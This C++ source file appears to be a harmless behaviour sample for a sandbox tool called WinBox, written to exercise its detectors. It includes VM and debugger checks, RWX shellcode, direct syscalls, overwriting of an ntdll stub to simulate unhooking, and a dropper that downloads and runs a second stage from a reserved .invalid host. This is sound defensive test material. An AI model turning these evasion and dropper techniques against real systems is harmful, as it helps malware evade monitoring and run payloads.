// behavior_sample.cpp - harmless program that performs the kinds of operations WinBox detects.
// Everything it creates is removed again. Run:  winbox --same-console behavior_sample.exe
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <stdio.h>
#include <string.h>

#include <windns.h>
#include <winhttp.h>
#include <vector>

#pragma comment(lib, "ws2_32.lib")
#pragma comment(lib, "dnsapi.lib")
#pragma comment(lib, "winhttp.lib")

static void Step(const char* s) { printf("[sample] %s\n", s); }

int main()
{
    Step("file: drop a file with a PE header, rename it, delete it");
    wchar_t dir[MAX_PATH], path[MAX_PATH], renamed[MAX_PATH];
    GetTempPathW(MAX_PATH, dir);
    swprintf_s(path, L"%lswinbox_sample.bin", dir);
    swprintf_s(renamed, L"%lswinbox_sample_renamed.bin", dir);
    HANDLE f = CreateFileW(path, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
    if (f != INVALID_HANDLE_VALUE) {
        const char data[] = "MZ\x90\x00 fake PE header written by the WinBox sample";
        DWORD w;
        WriteFile(f, data, sizeof(data), &w, nullptr);
        CloseHandle(f);
    }
    MoveFileExW(path, renamed, MOVEFILE_REPLACE_EXISTING);
    DeleteFileW(renamed);

    Step("registry: create key, set values, delete it");
    HKEY key;
    if (RegCreateKeyExW(HKEY_CURRENT_USER, L"Software\\WinBoxSample", 0, nullptr, 0, KEY_ALL_ACCESS, nullptr, &key, nullptr) == ERROR_SUCCESS) {
        const wchar_t text[] = L"C:\\fake\\payload.exe";
        RegSetValueExW(key, L"Payload", 0, REG_SZ, (const BYTE*)text, sizeof(text));
        DWORD v = 1337;
        RegSetValueExW(key, L"Counter", 0, REG_DWORD, (const BYTE*)&v, sizeof(v));
        RegCloseKey(key);
        RegDeleteTreeW(HKEY_CURRENT_USER, L"Software\\WinBoxSample");
    }

    Step("vm checks: look for VirtualBox artifacts");
    GetFileAttributesW(L"C:\\Windows\\System32\\drivers\\VBoxGuest.sys");
    HKEY vm;
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SOFTWARE\\Oracle\\VirtualBox Guest Additions", 0, KEY_READ, &vm) == ERROR_SUCCESS)
        RegCloseKey(vm);

    Step("anti-debug: CheckRemoteDebuggerPresent");
    BOOL dbg = FALSE;
    CheckRemoteDebuggerPresent(GetCurrentProcess(), &dbg);

    Step("mutex: named infection marker");
    HANDLE mtx = CreateMutexW(nullptr, FALSE, L"Local\\WinBoxSampleMarker");

    Step("memory: RWX allocation + shellcode that calls Sleep(600)");
    BYTE* code = (BYTE*)VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (code) {
        // sub rsp,28h ; mov ecx,600 ; mov rax,&Sleep ; call rax ; add rsp,28h ; ret
        BYTE stub[] = {0x48, 0x83, 0xEC, 0x28, 0xB9, 0x58, 0x02, 0x00, 0x00, 0x48, 0xB8,
                       0, 0, 0, 0, 0, 0, 0, 0, 0xFF, 0xD0, 0x48, 0x83, 0xC4, 0x28, 0xC3};
        void* sleepFn = (void*)&Sleep;
        memcpy(stub + 11, &sleepFn, sizeof(sleepFn));
        memcpy(code, stub, sizeof(stub));
        ((void (*)())code)();
        VirtualFree(code, 0, MEM_RELEASE);
    }

    // ---- syscall-monitor detection tests (all harmless)
    {
        HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
        BYTE* page = (BYTE*)VirtualAlloc(nullptr, 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (page) {
            Step("monitor: private-memory code calls ntdll!NtYieldExecution directly");
            // sub rsp,28h ; mov rax,imm64 ; call rax ; add rsp,28h ; ret
            BYTE call[] = {0x48, 0x83, 0xEC, 0x28, 0x48, 0xB8, 0, 0, 0, 0, 0, 0, 0, 0, 0xFF, 0xD0, 0x48, 0x83, 0xC4, 0x28, 0xC3};
            void* yield = (void*)GetProcAddress(ntdll, "NtYieldExecution");
            memcpy(call + 6, &yield, sizeof(yield));
            memcpy(page, call, sizeof(call));
            ((void (*)())page)();

            Step("monitor: syscall instruction outside ntdll (invalid service number -> harmless error)");
            // mov r10,rcx ; mov eax,0FFFh ; syscall ; ret
            // (0x0FFF: past the end of the NT service table, bit 12 clear so the kernel does not
            //  treat it as a win32k call and try to make this a GUI thread)
            const BYTE direct[] = {0x4C, 0x8B, 0xD1, 0xB8, 0xFF, 0x0F, 0x00, 0x00, 0x0F, 0x05, 0xC3};
            memcpy(page + 64, direct, sizeof(direct));
            LONG st = ((LONG(*)())(page + 64))();
            printf("[sample]   status 0x%08lX\n", (unsigned long)st);
            VirtualFree(page, 0, MEM_RELEASE);
        }

        Step("monitor: overwrite the start of ntdll!NtLoadDriver (simulated unhooking), wait for the watchdog");
        BYTE* stub = (BYTE*)GetProcAddress(ntdll, "NtLoadDriver");
        DWORD old;
        if (stub && VirtualProtect(stub, 16, PAGE_EXECUTE_READWRITE, &old)) {
            const BYTE pristineLooking[] = {0x4C, 0x8B, 0xD1, 0xB8, 0x00, 0x00, 0x00, 0x00};
            memcpy(stub, pristineLooking, sizeof(pristineLooking));
            VirtualProtect(stub, 16, old, &old);
            Sleep(1500);
            printf("[sample]   NtLoadDriver now starts with %02X %02X (FF 25 = hook restored)\n", stub[0], stub[1]);
        }
    }

    Step("evasion: long sleep (try --sleep-cap 100)");
    Sleep(3000);

    Step("network: TCP connect to 127.0.0.1:9 (expected to be refused)");
    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) == 0) {
        SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        sockaddr_in addr{};
        addr.sin_family = AF_INET;
        addr.sin_port = htons(9);
        inet_pton(AF_INET, "127.0.0.1", &addr.sin_addr);
        connect(s, (sockaddr*)&addr, sizeof(addr));
        closesocket(s);

        // Outbound: 192.0.2.1 is TEST-NET-1 (RFC 5737), never routed - nothing leaves the host.
        Step("network: TCP connect to 192.0.2.1:80 and UDP sendto 192.0.2.1:53 (try --net loopback)");
        sockaddr_in out{};
        out.sin_family = AF_INET;
        inet_pton(AF_INET, "192.0.2.1", &out.sin_addr);
        out.sin_port = htons(80);
        SOCKET t = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);
        u_long nonBlocking = 1;
        ioctlsocket(t, FIONBIO, &nonBlocking);
        int rc = connect(t, (sockaddr*)&out, sizeof(out));
        printf("[sample]   connect -> %d (WSA error %d)\n", rc, rc ? WSAGetLastError() : 0);
        closesocket(t);
        SOCKET u = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
        out.sin_port = htons(53);
        const char query[] = "winbox-test";
        rc = sendto(u, query, sizeof(query), 0, (sockaddr*)&out, sizeof(out));
        printf("[sample]   sendto  -> %d (WSA error %d)\n", rc, rc < 0 ? WSAGetLastError() : 0);
        closesocket(u);

        // ".invalid" is reserved (RFC 2606) and never resolves.
        Step("dns: getaddrinfo + DnsQuery_W for winbox-test.invalid (try --dns sinkhole / block)");
        addrinfo* res = nullptr;
        rc = getaddrinfo("winbox-test.invalid", "80", nullptr, &res);
        printf("[sample]   getaddrinfo -> %d%s\n", rc, rc == 0 ? " (resolved)" : "");
        if (res)
            freeaddrinfo(res);
        PDNS_RECORD rec = nullptr;
        DNS_STATUS ds = DnsQuery_W(L"winbox-test.invalid", DNS_TYPE_A, DNS_QUERY_STANDARD, nullptr, &rec, nullptr);
        printf("[sample]   DnsQuery_W  -> %ld\n", (long)ds);
        if (rec)
            DnsRecordListFree(rec, DnsFreeRecordList);
        WSACleanup();
    }

    // Dropper behaviour: download a second stage over HTTP, save it, run it. Under WinBox the
    // download is answered by the fake internet with a harmless stand-in executable.
    Step("dropper: WinHTTP GET http://winbox-test.invalid/stage2.exe, save to TEMP, run it");
    HINTERNET hs = WinHttpOpen(L"WinBoxSample/1.0", WINHTTP_ACCESS_TYPE_NO_PROXY, nullptr, nullptr, 0);
    HINTERNET hc = hs ? WinHttpConnect(hs, L"winbox-test.invalid", 80, 0) : nullptr;
    HINTERNET hr = hc ? WinHttpOpenRequest(hc, L"GET", L"/stage2.exe", nullptr, nullptr, nullptr, 0) : nullptr;
    std::vector<char> body;
    if (hr && WinHttpSendRequest(hr, nullptr, 0, nullptr, 0, 0, 0) && WinHttpReceiveResponse(hr, nullptr)) {
        char chunk[8192];
        DWORD got = 0;
        while (WinHttpReadData(hr, chunk, sizeof(chunk), &got) && got)
            body.insert(body.end(), chunk, chunk + got);
    }
    printf("[sample]   downloaded %zu bytes (error %lu)\n", body.size(), body.empty() ? GetLastError() : 0);
    if (hr) WinHttpCloseHandle(hr);
    if (hc) WinHttpCloseHandle(hc);
    if (hs) WinHttpCloseHandle(hs);
    if (body.size() > 2 && body[0] == 'M' && body[1] == 'Z') {
        wchar_t stage2[MAX_PATH];
        swprintf_s(stage2, L"%lsstage2.exe", dir);
        HANDLE out = CreateFileW(stage2, GENERIC_WRITE, 0, nullptr, CREATE_ALWAYS, 0, nullptr);
        if (out != INVALID_HANDLE_VALUE) {
            DWORD w;
            WriteFile(out, body.data(), (DWORD)body.size(), &w, nullptr);
            CloseHandle(out);
            STARTUPINFOW s2{sizeof(s2)};
            PROCESS_INFORMATION p2{};
            if (CreateProcessW(stage2, nullptr, nullptr, nullptr, FALSE, 0, nullptr, nullptr, &s2, &p2)) {
                WaitForSingleObject(p2.hProcess, 10000);
                DWORD stageExit = 0;
                GetExitCodeProcess(p2.hProcess, &stageExit);
                printf("[sample]   stage 2 ran, exit code %lu\n", stageExit);
                CloseHandle(p2.hThread);
                CloseHandle(p2.hProcess);
            } else {
                printf("[sample]   could not start stage 2 (error %lu)\n", GetLastError());
            }
            DeleteFileW(stage2);
        }
    }

    Step("process: spawn a child (cmd /c echo) and open it");
    STARTUPINFOW si{sizeof(si)};
    PROCESS_INFORMATION pi{};
    wchar_t cmd[] = L"cmd.exe /c echo hello from the child";
    if (CreateProcessW(nullptr, cmd, nullptr, nullptr, FALSE, 0, nullptr, nullptr, &si, &pi)) {
        HANDLE h = OpenProcess(PROCESS_VM_READ | PROCESS_QUERY_INFORMATION, FALSE, pi.dwProcessId);
        if (h)
            CloseHandle(h);
        WaitForSingleObject(pi.hProcess, 10000);
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }

    if (mtx)
        CloseHandle(mtx);
    Step("done");
    return 0;
}
